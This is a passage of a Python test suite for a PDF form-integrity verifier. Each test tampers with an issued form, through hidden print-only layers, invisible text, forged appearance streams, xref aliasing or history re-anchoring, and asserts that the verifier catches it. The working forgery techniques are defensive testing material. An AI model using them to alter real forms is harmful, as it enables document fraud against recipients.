        w.update()
        ap_n = doc.xref_get_key(w.xref, "AP/N")[1]
        sneaky_form = overlay.new_stream_object(
            doc, "<</Type /XObject /Subtype /Form /BBox [0 0 100 20]>>", b"q Q"
        )
        doc.xref_set_key(w.xref, "AP", f"<</N {ap_n} /{ap_state} {sneaky_form} 0 R>>")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "annot_ap_state" for v in rep["violations"])


def test_attack_widget_rv_rich_text_value(forms_dir, tmp_path):
    """Adding /RV rich text value to a widget must fail without leaking its value."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / "widget_rv.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "성명")
        w.field_value = "홍길동"
        w.update()
        doc.xref_set_key(w.xref, "RV", "(<body><p>EVIL_RV_SECRET</p></body>)")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "annot_rich_text" for v in rep["violations"])
    _assert_value_free(rep, ["EVIL_RV_SECRET", "홍길동"])


def test_attack_acroform_need_appearances_true(forms_dir, tmp_path):
    """Setting /AcroForm /NeedAppearances true must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / "need_app.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        cat = doc.pdf_catalog()
        at, av = doc.xref_get_key(cat, "AcroForm")
        if at == "xref":
            doc.xref_set_key(int(av.split()[0]), "NeedAppearances", "true")
        else:
            doc.xref_set_key(cat, "AcroForm/NeedAppearances", "true")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "need_appearances_true" for v in rep["violations"])


def test_attack_ocg_print_only_layer_caught_by_audit_and_print_render(forms_dir, tmp_path):
    """OCG hidden on screen (/View OFF) but drawn on print (/Print ON) fails both OCG audit & print pass."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / "ocg_print_only.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        ocg = doc.add_ocg("PrintOnlyTamper", on=False)
        doc.xref_set_key(ocg, "Usage", "<</View<</ViewState/OFF>>/Print<</PrintState/ON>>>>")
        # Draw a solid black box OUTSIDE allowed rects on the print-only OCG layer!
        doc[0].draw_rect(pymupdf.Rect(30, 30, 120, 60), color=(0, 0, 0), fill=(0, 0, 0), oc=ocg)
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    codes = {v["code"] for v in rep["violations"]}
    assert "ocg_tampering" in codes
    assert "print_outside_edit" in codes
    assert "screen_print_mismatch" in codes
    # Confirm screen render saw 0 outside diff while print-intent pass caught it!
    assert rep["pages"][0]["outside_diff_pixels"] == 0
    assert rep["pages"][0]["print_outside_diff_pixels"] > 0


@pytest.mark.parametrize(
    "gs_name,gs_dict",
    [
        ("overprint_OP", "<</Type /ExtGState /OP true>>"),
        ("overprint_op", "<</Type /ExtGState /op true>>"),
        ("overprint_OPM", "<</Type /ExtGState /OPM 1>>"),
        ("blend_difference", "<</Type /ExtGState /BM /Difference>>"),
        ("blend_multiply", "<</Type /ExtGState /BM /Multiply>>"),
        ("soft_mask", "<</Type /ExtGState /SMask <</Type /Mask /S /Alpha>>>>"),
        ("alpha_ca", "<</Type /ExtGState /ca 0.5>>"),
        ("alpha_CA", "<</Type /ExtGState /CA 0.5>>"),
    ],
)
def test_attack_extgstate_forbidden_settings(forms_dir, tmp_path, gs_name, gs_dict):
    """Overprint, non-normal blend mode, soft-mask, or alpha < 1 in new ExtGState must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / f"gs_{gs_name}.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        gs_xref = doc.get_new_xref()
        doc.update_object(gs_xref, gs_dict)
        px = doc.page_xref(0)
        rt, rv = doc.xref_get_key(px, "Resources")
        if rt == "xref":
            doc.xref_set_key(int(rv.split()[0]), "ExtGState", f"<</GS9 {gs_xref} 0 R>>")
        else:
            doc.xref_set_key(px, "Resources/ExtGState", f"<</GS9 {gs_xref} 0 R>>")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "extgstate_forbidden" for v in rep["violations"]), (gs_name, rep["violations"])


@pytest.mark.parametrize(
    "cs_name,cs_def",
    [
        ("separation", "[/Separation /SpotBlack /DeviceGray <</FunctionType 2 /Domain [0 1] /C0 [1] /C1 [0] /N 1>>]"),
        ("devicen", "[/DeviceN [/Cyan /Spot] /DeviceCMYK <</FunctionType 2 /Domain [0 1] /C0 [0 0 0 0] /C1 [1 0 0 0] /N 1>>]"),
    ],
)
def test_attack_separation_and_devicen_colorspace(forms_dir, tmp_path, cs_name, cs_def):
    """Adding /Separation or /DeviceN colorspace on new content must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / f"cs_{cs_name}.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        cs_xref = doc.get_new_xref()
        doc.update_object(cs_xref, cs_def)
        px = doc.page_xref(0)
        rt, rv = doc.xref_get_key(px, "Resources")
        if rt == "xref":
            doc.xref_set_key(int(rv.split()[0]), "ColorSpace", f"<</CS9 {cs_xref} 0 R>>")
        else:
            doc.xref_set_key(px, "Resources/ColorSpace", f"<</CS9 {cs_xref} 0 R>>")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "disallowed_colorspace" for v in rep["violations"])


def test_attack_zero_line_width_in_new_content(forms_dir, tmp_path):
    """Using `0 w` device-dependent hairline in a newly added content stream must fail."""
    pol_pdf, pol = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / "zero_w.pdf"

    r = pymupdf.Rect(pol.fields[0].rect)
    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        h = page.mediabox.height
        x0, x1 = r.x0 + 4, r.x1 - 4
        y_pdf = h - (r.y0 + r.height / 2)
        stream = f"q 0 G 0 w {x0:.2f} {y_pdf:.2f} m {x1:.2f} {y_pdf:.2f} l S Q\n".encode()
        cs_xref = overlay.new_stream_object(doc, "<<>>", stream)
        px = doc.page_xref(0)
        ct, cv = doc.xref_get_key(px, "Contents")
        if ct == "array":
            new_c = cv[:-1] + f" {cs_xref} 0 R]"
        else:
            new_c = f"[{cv} {cs_xref} 0 R]"
        doc.xref_set_key(px, "Contents", new_c)
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "zero_line_width" for v in rep["violations"])


def test_attack_invisible_text_over_visible_paths(forms_dir, tmp_path):
    """Placing valid invisible text (3 Tr) over newly drawn visible vector paths must fail."""
    src = forms_dir / "form01-native.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    attack_pdf = tmp_path / "tr3_over_paths.pdf"

    pol = policy.create_from_fields(src, None, issuer="경로위조방지")
    pol.fields[1].required = True
    pol.fields[1].kind = "date"
    policy.embed(src, pol_pdf, pol)

    r = pymupdf.Rect(pol.fields[1].rect)
    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        # Insert valid hidden text (3 Tr) AND draw visible vector paths inside the same field rect.
        overlay.insert_hidden_text(doc[0], r, "2026-01-01")
        doc[0].draw_polyline(
            [(r.x0 + 5, r.y1 - 4), (r.x0 + 25, r.y0 + 4), (r.x0 + 45, r.y1 - 4)],
            color=(0, 0, 0),
            width=1.5,
        )
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "invisible_text_over_paths" for v in rep["violations"])
    _assert_value_free(rep, ["2026-01-01"])


# ------------------------------------------------------------------ 6. Revision count & intermediate history checks
def test_attack_excessive_revision_count_and_configurable_limit(forms_dir, tmp_path):
    """More than max_revisions (default 2) post-policy revisions must fail; limit is configurable."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    rev1 = tmp_path / "r1.pdf"
    rev2 = tmp_path / "r2.pdf"
    rev3 = tmp_path / "r3.pdf"

    for src_p, dst_p, val in ((pol_pdf, rev1, "가"), (rev1, rev2, "나"), (rev2, rev3, "다")):
        with overlay.open_copy(str(src_p), str(dst_p)) as doc:
            page = doc[0]
            w = next(w for w in page.widgets() if w.field_name == "성명")
            w.field_value = val
            w.update()
            overlay.save_incremental(doc)

    # 2 revisions passes default limit (2), fails when limit=1.
    rep2 = verify.verify(rev2)
    assert rep2["ok"] is True, rep2
    assert rep2["revisions"]["post_policy_count"] == 2
    rep2_strict = verify.verify(rev2, max_revisions=1)
    assert rep2_strict["ok"] is False
    assert any(v["code"] == "too_many_revisions" for v in rep2_strict["violations"])

    # 3 revisions fails default limit (2), passes when max_revisions=3.
    rep3 = verify.verify(rev3)
    assert rep3["ok"] is False
    assert any(v["code"] == "too_many_revisions" for v in rep3["violations"])
    rep3_allow = verify.verify(rev3, max_revisions=3)
    assert rep3_allow["ok"] is True, rep3_allow


def test_attack_full_13_digit_rrn_left_in_intermediate_revision(forms_dir, tmp_path):
    """A full 13-digit 주민번호 saved in an intermediate revision and later masked must fail (value-free)."""
    src = forms_dir / "form01-native.pdf"
    af_pdf = tmp_path / "fillable.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    rev1 = tmp_path / "rev1_full_rrn.pdf"
    rev2 = tmp_path / "rev2_masked_rrn.pdf"

    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    acroform.make_fillable(str(src), str(af_pdf), fields=det)
    pol = policy.create_from_fields(af_pdf, det, issuer="개인정보이력검증")
    by_name = {f.name: f for f in pol.fields}
    by_name["연락처"].kind = "rrn"
    by_name["연락처"].pattern = r"^\d{6}-\*{7}$"
    by_name["연락처"].required = True
    policy.embed(af_pdf, pol_pdf, pol)

    secret_full_rrn = "900101-1234567"
    masked_rrn = "900101-*******"

    # Revision 1: applicant accidentally saves full 13-digit RRN.
    with overlay.open_copy(str(pol_pdf), str(rev1)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "연락처")
        w.field_value = secret_full_rrn
        w.update()
        overlay.save_incremental(doc)

    # Revision 2: applicant corrects it to masked RRN (final state looks valid!).
    with overlay.open_copy(str(rev1), str(rev2)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "연락처")
        w.field_value = masked_rrn
        w.update()
        overlay.save_incremental(doc)

    rep = verify.verify(rev2)
    assert rep["ok"] is False
    pii_viols = [v for v in rep["violations"] if v["code"] == "personal_data_in_history"]
    assert pii_viols
    assert "personal data left in history" in pii_viols[0]["message"].lower()
    _assert_value_free(rep, [secret_full_rrn, masked_rrn, "1234567"])


def test_attack_invalid_value_in_intermediate_revision_caught_value_free(forms_dir, tmp_path):
    """An invalid pattern/kind value in an intermediate revision that is later fixed must still fail."""
    src = forms_dir / "form01-native.pdf"
    af_pdf = tmp_path / "fillable.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    rev1 = tmp_path / "rev1_bad.pdf"
    rev2 = tmp_path / "rev2_fixed.pdf"

    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    acroform.make_fillable(str(src), str(af_pdf), fields=det)
    pol = policy.create_from_fields(af_pdf, det, issuer="중간형식검증")
    by_name = {f.name: f for f in pol.fields}
    by_name["연락처"].pattern = r"010-\d{4}-\d{4}"
    by_name["연락처"].required = True
    policy.embed(af_pdf, pol_pdf, pol)

    bad_canary = "BAD_INTERMEDIATE_SECRET_999"
    good_val = "010-1234-5678"

    with overlay.open_copy(str(pol_pdf), str(rev1)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "연락처")
        w.field_value = bad_canary
        w.update()
        overlay.save_incremental(doc)

    with overlay.open_copy(str(rev1), str(rev2)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "연락처")
        w.field_value = good_val
        w.update()
        overlay.save_incremental(doc)

    rep = verify.verify(rev2)
    assert rep["ok"] is False
    assert any(v["code"] == "history_field_pattern" for v in rep["violations"])
    _assert_value_free(rep, [bad_canary, good_val])


# ------------------------------------------------------------------ Additional hardened-verifier regression attacks
def test_attack_dct_forged_sof_sampling_and_forged_log_rect(tmp_path):
    """Inflating final JPEG SOF sampling (4:4:4 -> 4:2:0) or writing a wider pdfpatch:Log rect must NOT widen MCU mask."""
    w_px, h_px = 256, 256
    base_arr = np.full((h_px, w_px, 3), 240, dtype=np.uint8)
    buf0 = io.BytesIO()
    Image.fromarray(base_arr, "RGB").save(buf0, format="JPEG", quality=90, subsampling=0)  # 4:4:4 -> 8x8 MCU
    base_jpg = buf0.getvalue()
    assert verify._parse_jpeg_mcu_size(base_jpg) == (8, 8)

    src_pdf = tmp_path / "dct444.pdf"
    with pymupdf.open() as doc:
        pg = doc.new_page(width=256.0, height=256.0)
        ix = overlay.new_stream_object(
            doc,
            f"<< /Type /XObject /Subtype /Image /Width {w_px} /Height {h_px} /ColorSpace /DeviceRGB /BitsPerComponent 8 >>",
            base_jpg,
            filter="/DCTDecode",
        )
        overlay.place_image(doc, pg, ix, pymupdf.Matrix(256.0, 0, 0, 256.0, 0, 0))
        doc.save(str(src_pdf))

    # Field [72, 72, 120, 88] is aligned to 8x8 MCUs [72..120) x [72..88), whereas a 16x16 grid would cover [64..128) x [64..96).
    pol = Policy(
        issuer="MCU위조차단",
        fields=[PolicyField(name="값", page=1, rect=[72.0, 72.0, 120.0, 88.0], kind="text")],
    )
    pol_pdf = tmp_path / "dct444.issued.pdf"
    policy.embed(src_pdf, pol_pdf, pol)

    attack_pdf = tmp_path / "dct444.forged_mcu.pdf"
    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        ix = int(doc[0].get_image_info(xrefs=True)[0]["xref"])
        px = overlay.decode_pixels(doc, ix)
        # Modify pixels at x=66..70 (inside a fake 16x16 MCU [64..80), but OUTSIDE base 8x8 MCU [72..120)).
        px[74:84, 66:70] = 30
        buf_evil = io.BytesIO()
        Image.fromarray(px, "RGB").save(buf_evil, format="JPEG", quality=90, subsampling=2)  # attacker switches to 4:2:0!
        doc.update_stream(ix, buf_evil.getvalue(), compress=False)
        doc.xref_set_key(ix, "Filter", "/DCTDecode")
        # Also write a forged wide rect in pdfpatch:Log claiming [64, 64, 128, 96] was edited.
        provenance.write_log(doc, [provenance.log_entry(page=1, rect=[64.0, 64.0, 128.0, 96.0], mode="fill")])
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    codes = {v["code"] for v in rep["violations"]}
    assert "background_reencoded" in codes
    assert "outside_edit" in codes
    assert "log_outside_allowed" in codes


def test_attack_stripped_r0_full_rewrite_then_reanchor(forms_dir, tmp_path):
    """Stripping R0 via full rewrite (keeping Policy in R0) and re-anchoring PolicyBase in R1 must fail even with --policy."""
    pol_pdf, pol = _issue_native(forms_dir, tmp_path)
    rewritten_r0 = tmp_path / "rewritten_r0.pdf"
    reanchored = tmp_path / "reanchored_r1.pdf"

    # Tamper outside allowed rects, full-rewrite keeping only pdfpatch:Policy (no PolicyBase, no R0).
    with pymupdf.open(pol_pdf) as doc:
        doc[0].draw_rect(pymupdf.Rect(70, 55, 140, 75), color=(0, 0, 0), fill=(0, 0, 0))
        doc.set_xml_metadata(
            '<?xpacket begin="\ufeff" id="W5M0MpCehiHzreSzNTczkc9d"?>'
            '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            '</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
        )
        doc.save(str(rewritten_r0), garbage=4, deflate=True)

    fake_base = hashlib.sha256(rewritten_r0.read_bytes()).hexdigest()
    with overlay.open_copy(str(rewritten_r0), str(reanchored)) as doc:
        doc.set_xml_metadata(
            '<?xpacket begin="\ufeff" id="W5M0MpCehiHzreSzNTczkc9d"?>'
            '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            f"<pdfpatch:PolicyBase>{fake_base}</pdfpatch:PolicyBase>"
            '</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
        )
        overlay.save_incremental(doc)

    rep = verify.verify(reanchored, policy=pol)
    assert rep["ok"] is False
    assert any(v["code"] == "history_missing" for v in rep["violations"])


def test_attack_xref_offset_aliasing_into_earlier_revision(forms_dir, tmp_path):
    """A post-policy xref entry aliasing an object offset inside an earlier revision must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    base_raw = pol_pdf.read_bytes()
    base_xref = _last_startxref(base_raw)

    with pymupdf.open(pol_pdf) as d:
        cat_xref = d.pdf_catalog()
        size = d.xref_length()

    # Locate an existing indirect object offset in R0 (e.g. `1 0 obj`).
    m_obj = re.search(rb"\b1 0 obj\b", base_raw)
    assert m_obj is not None
    r0_obj_off = m_obj.start()

    # Append a revision whose xref aliases new object `size` to `r0_obj_off` in R0!
    out = bytearray(base_raw)
    if not out.endswith(b"\n"):
        out.extend(b"\n")
    xref_off = len(out)
    out.extend(
        f"xref\n{size} 1\n{r0_obj_off:010d} 00000 n \n"
        f"trailer\n<</Size {size + 1} /Root {cat_xref} 0 R /Prev {base_xref}>>\n"
        f"startxref\n{xref_off}\n%%EOF\n".encode()
    )
    attack_pdf = tmp_path / "xref_alias.pdf"
    attack_pdf.write_bytes(bytes(out))

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] in ("invalid_xref_chain", "unparsable_revision") for v in rep["violations"])


def test_attack_indirect_ap_rollover_and_checkbox_v_as_mismatch(forms_dir, tmp_path):
    """Modifying an indirect /AP dict without touching the widget xref and /V vs /AS mismatch must fail."""
    src = forms_dir / "form01-native.pdf"
    af_pdf = tmp_path / "fillable.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    acroform.make_fillable(str(src), str(af_pdf), fields=det)
    # Convert one widget's /AP to an indirect dictionary BEFORE policy embed.
    af_ind = tmp_path / "fillable_indirect_ap.pdf"
    with overlay.open_copy(str(af_pdf), str(af_ind)) as doc:
        w = next(w for w in doc[0].widgets() if w.field_name == "성명")
        ap_str = doc.xref_get_key(w.xref, "AP")[1]
        ap_xref = doc.get_new_xref()
        doc.update_object(ap_xref, ap_str)
        doc.xref_set_key(w.xref, "AP", f"{ap_xref} 0 R")
        overlay.save_incremental(doc)

    pol = policy.create_from_fields(af_ind, det, issuer="간접외관검증")
    policy.embed(af_ind, pol_pdf, pol)

    # (a) Modify ONLY ap_xref (adding /R rollover state) without touching widget xref!
    attack_ind = tmp_path / "indirect_ap_r.pdf"
    with overlay.open_copy(str(pol_pdf), str(attack_ind)) as doc:
        sneaky = overlay.new_stream_object(doc, "<</Type /XObject /Subtype /Form /BBox [0 0 100 20]>>", b"q Q")
        doc.xref_set_key(ap_xref, "R", f"{sneaky} 0 R")
        overlay.save_incremental(doc)
    rep_ind = verify.verify(attack_ind)
    assert rep_ind["ok"] is False
    assert any(v["code"] == "annot_ap_state" for v in rep_ind["violations"])

    # (b) Checkbox /V /Yes while /AS /Off (claims checked in /V, renders unchecked on screen & print).
    attack_cb = tmp_path / "checkbox_v_as_lie.pdf"
    with overlay.open_copy(str(pol_pdf), str(attack_cb)) as doc:
        cb = next(w for w in doc[0].widgets() if w.field_name == "신규")
        doc.xref_set_key(cb.xref, "V", "/Yes")
        doc.xref_set_key(cb.xref, "AS", "/Off")
        overlay.save_incremental(doc)
    rep_cb = verify.verify(attack_cb)
    assert rep_cb["ok"] is False
    assert any(v["code"] == "appearance_value_mismatch" for v in rep_cb["violations"])


def test_attack_empty_appearance_with_nonempty_widget_v(forms_dir, tmp_path):
    """Setting widget /V without drawing any visible appearance (/AP/N left blank) must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / "empty_ap_v.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        w = next(w for w in doc[0].widgets() if w.field_name == "성명")
        doc.xref_set_key(w.xref, "V", "(SECRET_INVISIBLE_NAME)")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "appearance_value_mismatch" for v in rep["violations"])
    _assert_value_free(rep, ["SECRET_INVISIBLE_NAME"])


def test_attack_invisible_text_outside_allowed_rects(forms_dir, tmp_path):
    """Injecting invisible 3 Tr text outside all allowed regions (0 pixel diff) must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / "outside_tr3.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        # Place invisible text over the printed title area (outside every allowed field rect).
        overlay.insert_hidden_text(doc[0], pymupdf.Rect(70, 55, 220, 75), "SECRET_HIDDEN_PAYLOAD")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "outside_hidden_text" for v in rep["violations"])
    _assert_value_free(rep, ["SECRET_HIDDEN_PAYLOAD"])
